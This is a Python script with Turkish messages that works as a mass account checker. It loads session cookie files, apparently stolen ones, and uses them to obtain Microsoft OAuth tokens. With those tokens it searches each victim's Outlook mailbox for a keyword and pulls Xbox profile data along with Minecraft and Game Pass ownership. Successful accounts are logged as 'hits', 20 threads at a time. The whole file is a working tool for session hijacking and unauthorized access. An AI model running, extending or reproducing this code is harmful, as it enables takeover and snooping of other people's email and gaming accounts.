import os
import sys
import re
import time
import json
import urllib.parse
import subprocess
import threading
import concurrent.futures
from datetime import datetime
from pathlib import Path

# ================= OTOMATİK KURULUM =================
def install_deps():
    try:
        import curl_cffi
    except ImportError:
        print("📦 Gerekli kütüphaneler kuruluyor...")
        subprocess.check_call([sys.executable, "-m", "pip", "install", "--quiet", "curl_cffi"])

install_deps()

from curl_cffi import requests

# ================= AYARLAR =================
THREADS = 20
COOKIES_DIR = Path("cookies")
RESULTS_DIR = Path("Fast_Results")
RESULTS_DIR.mkdir(exist_ok=True)
COOKIES_DIR.mkdir(exist_ok=True)

# Renkler
RED = "\033[91m"; GREEN = "\033[92m"; YELLOW = "\033[93m"; BLUE = "\033[94m"
CYAN = "\033[96m"; WHITE = "\033[97m"; RESET = "\033[0m"

_lock = threading.Lock()
_counters = {"hits": 0, "dead": 0, "done": 0, "total": 0}

# ================= COOKIE PARSE =================
def parse_cookie_file(filepath: Path):
    cookies_dict = {}
    email = filepath.stem
    content = ""
    try:
        content = filepath.read_text(encoding="utf-8", errors="ignore")
        for line in content.splitlines():
            parts = line.strip().split("\t")
            if len(parts) >= 7:
                domain, flag, path, secure, expiry, name, value = parts[:7]
                cookies_dict[name] = value
                
        # Email metin içinden bulunamazsa dosya adından al
        email_match = re.search(r'[\w\.-]+@[\w\.-]+\.\w+', content)
        if email_match: email = email_match.group(0)
    except Exception:
        pass
    return cookies_dict, email

# ================= API İSTEKLERİ =================
def get_outlook_token(cookies_dict):
    """Çerezleri kullanarak Outlook Graph API için token alır."""
    s = requests.Session(impersonate="safari17_0")
    s.cookies.update(cookies_dict)
    s.headers.update({"User-Agent": "Mozilla/5.0"})
    
    # Outlook için OAuth yetkilendirmesi
    oauth_url = "https://login.live.com/oauth20_authorize.srf?client_id=0000000048170EF2&redirect_uri=https://login.live.com/oauth20_desktop.srf&response_type=token&scope=service::outlook.office.com::MBI_SSL&display=touch&locale=en"
    try:
        r = s.get(oauth_url, allow_redirects=False, timeout=15)
        loc = r.headers.get("Location", "")
        if "#" in loc:
            return (urllib.parse.parse_qs(urllib.parse.urlparse(loc).fragment).get("access_token") or [""])[0]
    except Exception:
        pass
    return ""

def get_xbox_token(cookies_dict):
    """Çerezleri kullanarak Xbox API için token alır."""
    s = requests.Session(impersonate="safari17_0")
    s.cookies.update(cookies_dict)
    s.headers.update({"User-Agent": "Mozilla/5.0"})
    
    oauth_url = "https://login.live.com/oauth20_authorize.srf?client_id=00000000402B5328&redirect_uri=https://login.live.com/oauth20_desktop.srf&scope=service::user.auth.xboxlive.com::MBI_SSL&display=touch&response_type=token&locale=en"
    try:
        r = s.get(oauth_url, allow_redirects=False, timeout=15)
        loc = r.headers.get("Location", "")
        if "#" in loc:
            return (urllib.parse.parse_qs(urllib.parse.urlparse(loc).fragment).get("access_token") or [""])[0]
    except Exception:
        pass
    return ""

def search_outlook_keyword(token, keyword):
    """Outlook API üzerinden keyword arar."""
    if not token: return "Token Yok"
    url = f"https://outlook.office.com/api/v2.0/me/messages?$search=\"{keyword}\"&$top=1&$count=true"
    headers = {"Authorization": f"Bearer {token}", "Accept": "application/json"}
    try:
        r = requests.get(url, headers=headers, impersonate="safari17_0", timeout=15)
        if r.status_code == 200:
            data = r.json()
            # Eğer @odata.count dönmüyorsa, sonuç listesinin uzunluğuna bak
            if "@odata.count" in data:
                return f"{data['@odata.count']} mail"
            elif "value" in data and len(data["value"]) > 0:
                return "En az 1 mail var"
            else:
                return "0 mail"
        elif r.status_code == 401:
            return "Geçersiz Token"
        else:
            return f"API Hatası: {r.status_code}"
    except Exception:
        return "Hata"

def check_xbox_and_minecraft(cookies_dict):
    """Xbox ve Minecraft bilgilerini çeker."""
    res = {"gt": "N/A", "gs": "0", "mc": "Yok", "gp": "Yok"}
    s = requests.Session(impersonate="safari17_0")
    s.cookies.update(cookies_dict)
    
    ms_token = get_xbox_token(cookies_dict)
    if not ms_token: return res
    
    xh = {'Content-Type': 'application/json', 'Accept': 'application/json'}
    pl = {"Properties": {"AuthMethod": "RPS", "SiteName": "user.auth.xboxlive.com", "RpsTicket": ms_token}, "RelyingParty": "http://auth.xboxlive.com", "TokenType": "JWT"}
    
    try:
        xr = s.post('https://user.auth.xboxlive.com/user/authenticate', json=pl, headers=xh, timeout=15)
        if xr.status_code != 200: return res
        xt = xr.json()['Token']
        uhs = xr.json()['DisplayClaims']['xui'][0]['uhs']
        
        # Profil
        xp = {"Properties": {"SandboxId": "RETAIL", "UserTokens": [xt]}, "RelyingParty": "http://xboxlive.com", "TokenType": "JWT"}
        xmr = s.post('https://xsts.auth.xboxlive.com/xsts/authorize', json=xp, headers=xh, timeout=15)
        if xmr.status_code == 200:
            xsts_token = xmr.json()['Token']
            ah = {"Authorization": f"XBL3.0 x={uhs};{xsts_token}", "x-xbl-contract-version": "2", "Accept": "application/json"}
            pr = s.get("https://profile.xboxlive.com/users/me/profile/settings?settings=Gamertag,Gamerscore", headers=ah, timeout=15)
            if pr.status_code == 200:
                for item in pr.json().get('profileUsers', [{}])[0].get('settings', []):
                    if item.get('id') == 'Gamertag': res['gt'] = item.get('value', 'N/A')
                    elif item.get('id') == 'Gamerscore': res['gs'] = item.get('value', '0')
                    
        # Minecraft
        xp_mc = {"Properties": {"SandboxId": "RETAIL", "UserTokens": [xt]}, "RelyingParty": "rp://api.minecraftservices.com/", "TokenType": "JWT"}
        xmr_mc = s.post('https://xsts.auth.xboxlive.com/xsts/authorize', json=xp_mc, headers=xh, timeout=15)
        if xmr_mc.status_code == 200:
            xmt = xmr_mc.json()['Token']
            ma = s.post('https://api.minecraftservices.com/authentication/login_with_xbox', json={'identityToken': f"XBL3.0 x={uhs};{xmt}"}, headers={'Content-Type': 'application/json'}, timeout=15)
            if ma.status_code == 200:
                mt = ma.json().get('access_token')
                if mt:
                    er = s.get('https://api.minecraftservices.com/entitlements/mcstore', headers={'Authorization': f'Bearer {mt}'}, timeout=15)
                    if er.status_code == 200:
                        mce = er.text
                        if 'product_game_pass_ultimate' in mce: res['gp'] = "Ultimate"
                        elif 'product_game_pass_pc' in mce: res['gp'] = "PC"
                        if 'product_minecraft' in mce:
                            res['mc'] = "Var"
    except Exception:
        pass
    return res

# ================= İŞÇİ (THREAD) =================
def process_cookie_file(filepath: Path, keyword: str):
    cookies, email = parse_cookie_file(filepath)
    if not cookies:
        with _lock:
            _counters["dead"] += 1; _counters["done"] += 1
        return

    # 1. Outlook Token & Keyword Arama
    out_token = get_outlook_token(cookies)
    search_res = search_outlook_keyword(out_token, keyword) if out_token else "Outlook Geçersiz"

    # 2. Xbox & Minecraft Kontrolü
    xbox_res = check_xbox_and_minecraft(cookies)

    # 3. Sonucu Kaydet
    with _lock:
        _counters["done"] += 1
        if out_token or xbox_res['gt'] != "N/A" or search_res == "En az 1 mail var":
            _counters["hits"] += 1
            
            output_data = {
                "Email": email,
                "Keyword_Result": search_res,
                "Xbox_Gamertag": xbox_res['gt'],
                "Xbox_Gamerscore": xbox_res['gs'],
                "Minecraft": xbox_res['mc'],
                "GamePass": xbox_res['gp']
            }
            
            # JSON ve TXT olarak kaydet
            safe_name = "".join(c if c.isalnum() else "_" for c in email)
            with open(RESULTS_DIR / f"{safe_name}.txt", "w", encoding="utf-8") as f:
                f.write(json.dumps(output_data, indent=4, ensure_ascii=False))
            
            print(f"{GREEN}[HIT]{RESET} {email} | Keyword: {search_res} | Xbox: {xbox_res['gt']} | MC: {xbox_res['mc']} | GP: {xbox_res['gp']}")
        else:
            _counters["dead"] += 1

# ================= ANA DÖNGÜ =================
def main():
    print(f"{CYAN}[*] Cookie klasörü: '{COOKIES_DIR.absolute()}'{RESET}")
    files = list(COOKIES_DIR.rglob("*.txt"))
    if not files:
        print(f"{RED}[!] Klasörde .txt dosyası bulunamadı.{RESET}")
        return
        
    keyword = input(f"{YELLOW}[?]{RESET} Outlook'ta aranacak kelime (örn: supercell): ").strip()
    if not keyword: keyword = "supercell"

    _counters["total"] = len(files)
    print(f"{CYAN}[*] {len(files)} dosya bulundu. {THREADS} thread ile taranıyor...{RESET}\n")

    start = time.time()
    with concurrent.futures.ThreadPoolExecutor(max_workers=THREADS) as executor:
        futures = {executor.submit(process_cookie_file, f, keyword): f for f in files}
        for future in concurrent.futures.as_completed(futures):
            pass

    elapsed = time.time() - start
    print(f"\n{CYAN}[*] Bitti! {elapsed:.1f} saniye sürdü.{RESET}")
    print(f"{GREEN}[*] Başarılı/Hit: {_counters['hits']}{RESET}")
    print(f"{RED}[*] Başarısız/Dead: {_counters['dead']}{RESET}")
    print(f"{YELLOW}[*] Sonuçlar '{RESULTS_DIR}' klasörüne kaydedildi.{RESET}")

if __name__ == "__main__":
    main()
